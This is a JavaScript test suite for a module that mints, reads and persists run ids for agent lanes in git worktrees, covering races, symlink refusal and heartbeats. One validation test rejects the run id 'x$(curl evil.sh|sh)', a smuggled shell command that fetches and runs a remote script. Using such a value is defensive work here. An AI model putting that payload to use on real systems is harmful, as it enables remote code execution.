  assert.equal(resolveRunId(piSessionEnv("ninth", ninth), { cwd }), "pi-session-ninth");
  const cycle = piSessionFile(root, "cycle", path.join(root, "cycle.jsonl"));
  let opened = 0;
  const trackedFs = { ...fs, openSync(file, ...args) { if (file === cycle) opened++; return fs.openSync(file, ...args); } };
  assert.equal(resolveRunId(piSessionEnv("cycle", cycle), { cwd, fs: trackedFs }), "pi-session-cycle");
  assert.equal(opened, 8);
});

test("a repeat Pi successor claim refreshes the heartbeat and preserves id, mint time and path", () => {
  const { root, nested: cwd } = laneWorktree("pi-session-incumbent");
  const env = piSessionEnv("successor", piSessionFile(root, "successor", piSessionFile(root, "parent")), "parent");
  const statePath = runContextPath(root);
  const mintedAt = "2026-12-20T00:00:00Z";
  const expected = { runId: "pi-session-successor", minted: false, statePath };
  assert.equal(resolveRunId(env, { cwd }), expected.runId);
  assert.deepEqual(ensureLaneRunContext({ env, cwd, mintedAt }), expected);
  assert.deepEqual(readRunContext({ root }), { runId: expected.runId, mintedAt });
  const now = new Date("2026-12-20T12:00:00Z");
  assert.equal(refreshRunContextHeartbeat({ env, cwd, now }), "2026-12-20T12:00:00.000Z");
  assert.deepEqual(ensureLaneRunContext({ env, cwd, mintedAt: "2026-12-21T00:00:00Z" }), expected);
  assert.deepEqual(readRunContext({ root }), { runId: expected.runId, mintedAt, lastHeartbeatAt: "2026-12-20T12:00:00.000Z" });
});

test("a Pi successor replaces only its own hard-linked lane file", () => {
  const { root, nested: cwd } = laneWorktree("pi-session-incumbent");
  const statePath = runContextPath(root);
  const otherStatePath = runContextPath(laneWorktree(null).root);
  const previous = fs.readFileSync(statePath, "utf8");
  fs.mkdirSync(path.dirname(otherStatePath), { recursive: true });
  fs.linkSync(statePath, otherStatePath);
  const env = piSessionEnv("successor", undefined, "parent");
  const mintedAt = "2026-12-20T00:00:00Z";
  assert.deepEqual(ensureLaneRunContext({ env, cwd, mintedAt }), { runId: "pi-session-successor", minted: false, statePath });
  assert.deepEqual(readRunContext({ root }), { runId: "pi-session-successor", mintedAt });
  assert.equal(fs.readFileSync(otherStatePath, "utf8"), previous);
});

for (const failingOperation of ["writeFileSync", "renameSync"]) {
  test(`a failed Pi successor ${failingOperation} preserves the previous record and cleans up the temporary file`, () => {
    const { root, nested: cwd } = laneWorktree("pi-session-incumbent");
    const statePath = runContextPath(root);
    const previous = fs.readFileSync(statePath, "utf8");
    const error = Object.assign(new Error("injected publication failure"), { code: "EIO" });
    const failingFs = {
      ...fs,
      [failingOperation](destination) {
        if (failingOperation === "writeFileSync") fs.writeFileSync(destination, "{", "utf8");
        throw error;
      },
    };
    const env = piSessionEnv("successor", undefined, "parent");
    const mintedAt = "2026-12-20T00:00:00Z";
    assert.throws(() => ensureLaneRunContext({ env, cwd, mintedAt, fs: failingFs }), error);
    assert.equal(fs.readFileSync(statePath, "utf8"), previous);
    assert.deepEqual(fs.readdirSync(path.dirname(statePath)), [path.basename(statePath)]);
  });
}

test("resolveRunId accepts only a well-formed run id from the run-context file", () => {
  for (const runId of ["devloops-3f2c1e84-1a2b-4c3d-8e9f-0a1b2c3d4e5f", "pi:session.abc-123"]) {
    assert.equal(resolveRunId({}, { cwd: laneWorktree(runId).root }), runId);
  }
  for (const runId of ["x$(curl evil.sh|sh)", "a b", "run;id", "a".repeat(129)]) {
    assert.equal(resolveRunId({}, { cwd: laneWorktree(runId).root }), null, JSON.stringify(runId));
  }
  // writeRunContext refuses an empty id, so write that file by hand.
  const empty = laneWorktree(null);
  fs.mkdirSync(path.join(empty.root, ".pi"), { recursive: true });
  fs.writeFileSync(runContextPath(empty.root), JSON.stringify({ runId: "" }));
  assert.equal(resolveRunId({}, { cwd: empty.root }), null);
});

test("resolveRunId resolves null for a missing, unreadable or malformed run-context file", () => {
  assert.equal(resolveRunId({}, { cwd: laneWorktree(null).nested }), null);
  const malformed = laneWorktree(null);
  fs.mkdirSync(path.join(malformed.root, ".pi"), { recursive: true });
  fs.writeFileSync(runContextPath(malformed.root), "{not json");
  assert.equal(resolveRunId({}, { cwd: malformed.root }), null);
  fs.writeFileSync(runContextPath(malformed.root), JSON.stringify({ runId: "  " }));
  assert.equal(resolveRunId({}, { cwd: malformed.root }), null);
  const unreadable = laneWorktree();
  const throwingFs = { ...fs, readFileSync() { throw Object.assign(new Error("EACCES"), { code: "EACCES" }); } };
  assert.equal(resolveRunId({}, { cwd: unreadable.root, fs: throwingFs }), null);
  // Outside any checkout there is no worktree root to read from.
  const bare = makeTempRoot();
  fs.mkdirSync(path.join(bare, ".git")); // a main checkout, so a TMPDIR inside a linked worktree cannot leak its run id in
  writeRunContext({ runId: "outside", root: bare });
  assert.equal(resolveRunId({}, { cwd: bare }), null);
});

test("the main checkout's run-context file is never a lane identity", () => {
  // A main checkout has a `.git` directory; a headless run may have left a run-context file there.
  const main = makeTempRoot();
  fs.mkdirSync(path.join(main, ".git"));
  writeRunContext({ runId: "devloops-headless", root: main });
  assert.equal(resolveRunId({}, { cwd: main }), null);
  assert.equal(ensureLaneRunContext({ env: {}, cwd: main }), null);
  assert.equal(readRunContext({ root: main }).runId, "devloops-headless");
});

test("native Codex identity is never overridden by a persisted run id", () => {
  const { env, file } = codexFixture();
  const { root } = laneWorktree("devloops-competing");
  assert.equal(resolveRunId(env, { cwd: root }), `codex-thread-${codexId}`);
  assert.equal(ensureLaneRunContext({ env, cwd: root }), null);
  fs.unlinkSync(file);
  // Unverified Codex fails closed instead of borrowing the file's id.
  assert.equal(resolveRunId(env, { cwd: root }), null);
  assert.equal(ensureLaneRunContext({ env, cwd: root }), null);
  assert.equal(readRunContext({ root }).runId, "devloops-competing");
  const fresh = laneWorktree(null);
  assert.equal(ensureLaneRunContext({ env, cwd: fresh.nested }), null);
  assert.equal(fs.existsSync(runContextPath(fresh.root)), false);
});

for (const runId of [null, "pi-session-unrelated"]) {
  test(`Claude does not publish an inherited Pi id over ${runId === null ? "a missing file" : "a different id"}`, () => {
    const { root, nested: cwd } = laneWorktree(runId);
    const env = { ...piSessionEnv("child", undefined, "parent"), CLAUDECODE: "1" };
    assert.deepEqual(ensureLaneRunContext({ env, cwd }), { runId: "pi-session-child", minted: false, statePath: null });
    if (runId === null) assert.equal(fs.existsSync(runContextPath(root)), false);
    else assert.deepEqual(readRunContext({ root }), { runId, mintedAt: "2026-11-16T00:00:00Z" });
  });
}

test("Claude reuses a matching lane file for an inherited Pi id without minting", () => {
  const { root, nested: cwd } = laneWorktree("pi-session-child");
  const env = { ...piSessionEnv("child", undefined, "parent"), CLAUDECODE: "1" };
  assert.deepEqual(ensureLaneRunContext({ env, cwd, mintedAt: "2026-12-20T00:00:00Z" }), {
    runId: "pi-session-child", minted: false, statePath: runContextPath(root),
  });
  assert.deepEqual(readRunContext({ root }), { runId: "pi-session-child", mintedAt: "2026-11-16T00:00:00Z" });
});

for (const [marker, runId] of [["DEVLOOPS_RUN_ID", "env-run"], ["PI_SUBAGENT_RUN_ID", "legacy-run"]]) {
  test(`Claude persists an explicit ${marker} carrier despite inherited Pi markers`, () => {
    const { root, nested: cwd } = laneWorktree(null);
    const env = { ...piSessionEnv("child", undefined, "parent"), CLAUDECODE: "1", [marker]: runId };
    const mintedAt = "2026-12-20T00:00:00Z";
    assert.deepEqual(ensureLaneRunContext({ env, cwd, mintedAt }), { runId, minted: false, statePath: runContextPath(root) });
    assert.deepEqual(readRunContext({ root }), { runId, mintedAt });
  });
}

for (const replacement of [null, "run-B"]) {
  test(`Claude file-only startup does not republish a lane id after ${replacement === null ? "handoff" : "replacement"}`, () => {
    const { root, nested: cwd } = laneWorktree("run-A");
    const statePath = runContextPath(root);
    let laneOpens = 0;
    const racingFs = {
      ...fs,
      openSync(file, ...args) {
        if (file === statePath && ++laneOpens === 2) {
          if (replacement === null) fs.unlinkSync(statePath);
          else writeRunContext({ root, runId: replacement });
        }
        return fs.openSync(file, ...args);
      },
    };
    assert.deepEqual(ensureLaneRunContext({ env: { CLAUDECODE: "1" }, cwd, fs: racingFs }), {
      runId: "run-A", minted: false, statePath: null,
    });
    assert.equal(laneOpens, 2);
    assert.equal(readRunContext({ root })?.runId ?? null, replacement);
  });
}

test("ensureLaneRunContext mints into the worktree once and then reuses the file", () => {
  const { root, nested } = laneWorktree(null);
  const minted = ensureLaneRunContext({ env: {}, cwd: nested, mintedAt: "2026-11-16T00:00:00Z" });
  assert.equal(minted.minted, true);
  assert.equal(minted.statePath, runContextPath(root));
  assert.equal(readRunContext({ root }).runId, minted.runId);
  assert.deepEqual(ensureLaneRunContext({ env: {}, cwd: root }), { runId: minted.runId, minted: false, statePath: runContextPath(root) });
  // An env run id keeps precedence and is persisted for later env-free writers, without minting.
  assert.deepEqual(ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "env-run" }, cwd: root }), { runId: "env-run", minted: false, statePath: runContextPath(root) });
  assert.equal(readRunContext({ root }).runId, "env-run");
  assert.deepEqual(ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "env-run" }, cwd: root }), { runId: "env-run", minted: false, statePath: runContextPath(root) });
  // A malformed env id is never persisted and reports no file.
  assert.deepEqual(ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "bad id" }, cwd: root }), { runId: "bad id", minted: false, statePath: null });
  assert.equal(readRunContext({ root }).runId, "env-run");
  const fresh = laneWorktree(null);
  ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "env-run" }, cwd: fresh.nested });
  assert.equal(readRunContext({ root: fresh.root }).runId, "env-run");
  const outside = makeTempRoot();
  fs.mkdirSync(path.join(outside, ".git")); // a main checkout, independent of any ancestor of os.tmpdir()
  assert.equal(ensureLaneRunContext({ env: {}, cwd: outside }), null);
});

test("resolveRunContextRoot accepts only a .git file naming a worktrees/<name> git dir", () => {
  const dirFor = (gitdir) => {
    const root = makeTempRoot();
    fs.writeFileSync(path.join(root, ".git"), `gitdir: ${gitdir}\n`);
    return root;
  };
  const accepted = dirFor("/repo/.git/worktrees/issue-3224");
  assert.equal(resolveRunContextRoot(accepted), accepted);
  // A submodule checkout also has a .git file, but its gitdir lies under modules/.
  for (const gitdir of ["../.git/modules/sub", "/repo/.git/modules/sub"]) {
    const rejected = dirFor(gitdir);
    assert.equal(resolveRunContextRoot(rejected), null, gitdir);
    writeRunContext({ runId: "left-by-headless", root: rejected });
    assert.equal(resolveRunId({}, { cwd: rejected }), null, gitdir);
  }
});

test("ensureLaneRunContext mints through ensureRunId and ensureRunId atomic reuses a concurrent winner", () => {
  const lane = laneWorktree(null);
  const viaLane = ensureLaneRunContext({ env: {}, cwd: lane.root });
  assert.equal(viaLane.minted, true);
  assert.equal(readRunContext({ root: lane.root }).runId, viaLane.runId);
  // ensureRunId is the minting primitive: an atomic call against an existing usable file reuses its id.
  const winner = laneWorktree("devloops-winner");
  const lost = ensureRunId({ env: {}, root: winner.root, atomic: true });
  assert.deepEqual({ ...lost }, { runId: "devloops-winner", minted: false, statePath: null });
  assert.equal(readRunContext({ root: winner.root }).runId, "devloops-winner");
  // An unusable existing file is replaced.
  const broken = laneWorktree(null);
  fs.mkdirSync(path.dirname(runContextPath(broken.root)), { recursive: true });
  fs.writeFileSync(runContextPath(broken.root), "not json");
  const replaced = ensureRunId({ env: {}, root: broken.root, atomic: true });
  assert.equal(replaced.minted, true);
  assert.equal(readRunContext({ root: broken.root }).runId, replaced.runId);
});

test("carrier-free Claude startup refuses a FIFO without replacing the lane entry", () => {
  const { root } = laneWorktree(null);
  const file = runContextPath(root);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  // Model a replaceable FIFO with a regular stand-in, so the test needs no platform-specific pipe creation.
  fs.writeFileSync(file, "pipe endpoint");
  const fifo = { isFile: () => false, isSymbolicLink: () => false };
  const fifoFs = {
    ...fs,
    lstatSync(target) { return target === file ? fifo : fs.lstatSync(target); },
    fstatSync() { return fifo; },
  };
  assert.throws(() => ensureLaneRunContext({ env: { [CLAUDE_HARNESS_MARKER]: "1" }, cwd: root, fs: fifoFs }), {
    code: "RUN_CONTEXT_NOT_REGULAR_FILE",
    path: file,
    message: /remove the non-regular entry and retry the claim/,
  });
  assert.equal(fs.readFileSync(file, "utf8"), "pipe endpoint");
  assert.deepEqual(fs.readdirSync(path.dirname(file)), [path.basename(file)]);
});

test("ensureLaneRunContext excludes the run-context file once in the common git dir", () => {
  const common = makeTempRoot();
  fs.mkdirSync(path.join(common, "info"));
  fs.writeFileSync(path.join(common, "info", "exclude"), "# existing\n");
  const root = makeTempRoot();
  fs.writeFileSync(path.join(root, ".git"), `gitdir: ${path.join(common, "worktrees", "lane")}\n`);
  ensureLaneRunContext({ env: {}, cwd: root });
  fs.unlinkSync(runContextPath(root));
  ensureLaneRunContext({ env: {}, cwd: root });
  const lines = fs.readFileSync(path.join(common, "info", "exclude"), "utf8").split("\n").filter((line) => line === ".pi/dev-loop-run-context.json");
  assert.equal(lines.length, 1);
  assert.match(fs.readFileSync(path.join(common, "info", "exclude"), "utf8"), /^# existing\n/);
});

test("ensureLaneRunContext excludes the run-context file when an env id is persisted first", () => {
  const common = makeTempRoot();
  fs.mkdirSync(path.join(common, "info"));
  const root = makeTempRoot();
  fs.writeFileSync(path.join(root, ".git"), `gitdir: ${path.join(common, "worktrees", "lane")}\n`);
  ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "env-run" }, cwd: root });
  assert.equal(readRunContext({ root }).runId, "env-run");
  assert.match(fs.readFileSync(path.join(common, "info", "exclude"), "utf8"), /^\.pi\/dev-loop-run-context\.json$/m);
});

test("concurrent lane startups in a fresh worktree converge on one persisted id", async () => {
  const { root } = laneWorktree(null);
  const here = new URL("../src/loop/run-context.mjs", import.meta.url).href;
  const code = `import { ensureLaneRunContext } from ${JSON.stringify(here)}; const r = ensureLaneRunContext({ env: {}, cwd: process.argv[1] }); console.log(JSON.stringify({ runId: r.runId, statePath: r.statePath }));`;
  const { execFile } = await import("node:child_process");
  const run = () => new Promise((resolve, reject) => execFile(process.execPath, ["--input-type=module", "-e", code, root], (e, out) => (e ? reject(e) : resolve(JSON.parse(out.trim())))));
  const results = await Promise.all(Array.from({ length: 6 }, run));
  const ids = results.map((r) => r.runId);
  assert.equal(new Set(ids).size, 1);
  assert.equal(readRunContext({ root }).runId, ids[0]);
  // A lost race still reports the file that holds the id.
  for (const r of results) assert.equal(r.statePath, runContextPath(root));
});

test("a symlinked .pi dir or run-context file is rejected, never written through (PR 3235)", () => {
  const outside = makeTempRoot();
  const victim = path.join(outside, "victim.txt");
  fs.writeFileSync(victim, "keep");
  const fileLink = laneWorktree(null);
  fs.mkdirSync(path.join(fileLink.root, ".pi"));
  fs.symlinkSync(victim, runContextPath(fileLink.root));
  assert.throws(() => writeRunContext({ runId: "x", root: fileLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  assert.throws(() => ensureLaneRunContext({ env: {}, cwd: fileLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  assert.throws(() => ensureLaneRunContext({ env: { DEVLOOPS_RUN_ID: "env-run" }, cwd: fileLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  // Reuse refuses too: a symlinked run-context file holding valid JSON is not reported as the lane file.
  const reuseLink = laneWorktree(null);
  fs.mkdirSync(path.join(reuseLink.root, ".pi"));
  const target = path.join(outside, "valid.json");
  fs.writeFileSync(target, JSON.stringify({ runId: "devloops-linked" }));
  fs.symlinkSync(target, runContextPath(reuseLink.root));
  assert.throws(() => ensureLaneRunContext({ env: {}, cwd: reuseLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  fs.rmSync(target);
  const dirLink = laneWorktree(null);
  fs.symlinkSync(outside, path.join(dirLink.root, ".pi"));
  assert.throws(() => writeRunContext({ runId: "x", root: dirLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  assert.throws(() => ensureLaneRunContext({ env: {}, cwd: dirLink.root }), { code: "RUN_CONTEXT_SYMLINK" });
  assert.equal(fs.readFileSync(victim, "utf8"), "keep");
  assert.deepEqual(fs.readdirSync(outside), ["victim.txt"]);
});

test("a symlink planted between the path check and linkSync is refused, not adopted as the winner (PR 3820)", () => {
  const outside = makeTempRoot();
  const target = path.join(outside, "valid.json");
  fs.writeFileSync(target, JSON.stringify({ runId: "devloops-linked" }));
  const { root } = laneWorktree(null);
  const racing = {
    ...fs,
    linkSync(src, dest) {
      fs.symlinkSync(target, dest);
      return fs.linkSync(src, dest); // EEXIST: the symlink now occupies the path
    },
  };
  assert.throws(() => writeRunContext({ runId: "x", root, atomic: true, fs: racing }), { code: "RUN_CONTEXT_SYMLINK" });
  const second = laneWorktree(null).root;
  assert.throws(() => ensureRunId({ env: {}, root: second, atomic: true, fs: racing }), { code: "RUN_CONTEXT_SYMLINK" });
});

test("ensureLaneRunContext reports the run-context path when a concurrent winner publishes first", () => {
  const { root } = laneWorktree(null);
  const racing = {
    ...fs,
    linkSync(src, dest) {
      fs.writeFileSync(dest, JSON.stringify({ runId: "devloops-winner", mintedAt: "2026-11-16T00:00:00Z" }));
      return fs.linkSync(src, dest); // EEXIST: the winner's file now occupies the path
    },
  };
  assert.deepEqual(ensureLaneRunContext({ env: {}, cwd: root, fs: racing }), { runId: "devloops-winner", minted: false, statePath: runContextPath(root) });
});

test("refreshRunContextHeartbeat stamps lastHeartbeatAt, keeps runId and mintedAt, and leaves no temp file (issue 1963)", () => {
  const { root, nested } = laneWorktree();
  const now = new Date("2026-11-30T10:00:00.000Z");
  assert.equal(refreshRunContextHeartbeat({ env: {}, cwd: nested, now }), "2026-11-30T10:00:00.000Z");
  assert.deepEqual(readRunContext({ root }), { runId: "devloops-lane", mintedAt: "2026-11-16T00:00:00Z", lastHeartbeatAt: "2026-11-30T10:00:00.000Z" });
  assert.deepEqual(fs.readdirSync(path.join(root, ".pi")), ["dev-loop-run-context.json"]);
});

test("refreshRunContextHeartbeat writes nothing for a foreign run id, the main checkout or a missing or corrupt file (issue 1963)", () => {
  const { root } = laneWorktree();
  const before = fs.readFileSync(runContextPath(root), "utf8");
  assert.equal(refreshRunContextHeartbeat({ env: { DEVLOOPS_RUN_ID: "other" }, cwd: root }), null);
  assert.equal(fs.readFileSync(runContextPath(root), "utf8"), before);
  const main = makeTempRoot();
  fs.mkdirSync(path.join(main, ".git"));
  writeRunContext({ runId: "x", root: main });
  assert.equal(refreshRunContextHeartbeat({ env: { DEVLOOPS_RUN_ID: "x" }, cwd: main }), null);
  assert.equal(refreshRunContextHeartbeat({ env: {}, cwd: laneWorktree(null).root }), null);
  const corrupt = laneWorktree(null);
  fs.mkdirSync(path.join(corrupt.root, ".pi"));
  fs.writeFileSync(runContextPath(corrupt.root), "{nope");
  assert.equal(refreshRunContextHeartbeat({ env: {}, cwd: corrupt.root }), null);
  assert.equal(readRunContext({ root: corrupt.root }), null);
});

test("readRunContext returns lastHeartbeatAt only when it is a string (issue 1963)", () => {
  const { root } = laneWorktree();
  fs.writeFileSync(runContextPath(root), JSON.stringify({ runId: "r", mintedAt: "m", lastHeartbeatAt: 5 }));
  assert.equal("lastHeartbeatAt" in readRunContext({ root }), false);
});

// A made-up Claude Code session id stands for each session.
const claudeSession = (session) => ({ [CLAUDE_HARNESS_MARKER]: "1", CLAUDE_CODE_SESSION_ID: session });

test("a lane id of the earlier format resolves unchanged, and an older writer's stamp keeps the session key", () => {
  const earlier = mintRunId();
  const { root } = laneWorktree(earlier);
  for (const env of [claudeSession("session-a"), claudeSession("session-b"), {}]) {
    assert.equal(ensureLaneRunContext({ env, cwd: root }).runId, earlier);
  }
  const keyed = laneWorktree(null).root;
  const { runId } = ensureLaneRunContext({ env: claudeSession("session-a"), cwd: keyed });
  assert.match(runId, /^devloops-[0-9a-f-]{36}\.[0-9a-f]{12}$/);
  // An older version stamps the file with these three fields.
  const { mintedAt } = readRunContext({ root: keyed });
  fs.writeFileSync(runContextPath(keyed), JSON.stringify({ runId, mintedAt, lastHeartbeatAt: "2026-11-30T10:00:00.000Z" }));
  const other = resolveRunId(claudeSession("session-b"), { cwd: keyed });
  assert.notEqual(other, runId);
  assert.equal(other.slice(0, -12), runId.slice(0, -12));
});

test("contexts without a Claude Code session id resolve beside a keyed lane file as before", () => {
  const { root } = laneWorktree(null);
  const { runId } = ensureLaneRunContext({ env: claudeSession("session-a"), cwd: root });
  // A Claude Code caller without a session id, and a caller without the harness marker, read the file.
  assert.equal(resolveRunId({ [CLAUDE_HARNESS_MARKER]: "1" }, { cwd: root }), runId);
  assert.equal(resolveRunId({ CLAUDE_CODE_SESSION_ID: "session-b" }, { cwd: root }), runId);
  // Pi, Codex and a DEVLOOPS_RUN_ID carrier keep their own sources.
  assert.equal(resolveRunId({ [NATIVE_PI_CHILD_MARKER]: "1", [NATIVE_PI_PARENT_SESSION_MARKER]: "p" }, { cwd: root }), "pi-session-p");
  assert.equal(resolveRunId({ CODEX_THREAD_ID: "not-a-thread" }, { cwd: root }), null);
  assert.equal(resolveRunId({ ...claudeSession("session-b"), DEVLOOPS_RUN_ID: "carrier" }, { cwd: root }), "carrier");
  // The main checkout never reads the file.
  const main = makeTempRoot();
  fs.mkdirSync(path.join(main, ".git"));
  fs.cpSync(path.join(root, ".pi"), path.join(main, ".pi"), { recursive: true });
  assert.equal(resolveRunId(claudeSession("session-b"), { cwd: main }), null);
});

test("two sessions that start at the same time without a lane file get two run ids", () => {
  const { root } = laneWorktree(null);
  let winner = null;
  // The first session publishes between the second session's read and its link.
  const racing = {
    ...fs,
    linkSync(src, dest) {
      winner = ensureLaneRunContext({ env: claudeSession("session-a"), cwd: root });
      return fs.linkSync(src, dest);
    },
  };
  const loser = ensureLaneRunContext({ env: claudeSession("session-b"), cwd: root, fs: racing });
  assert.equal(loser.minted, false);
  assert.equal(readRunContext({ root }).runId, winner.runId);
  assert.notEqual(loser.runId, winner.runId);
});
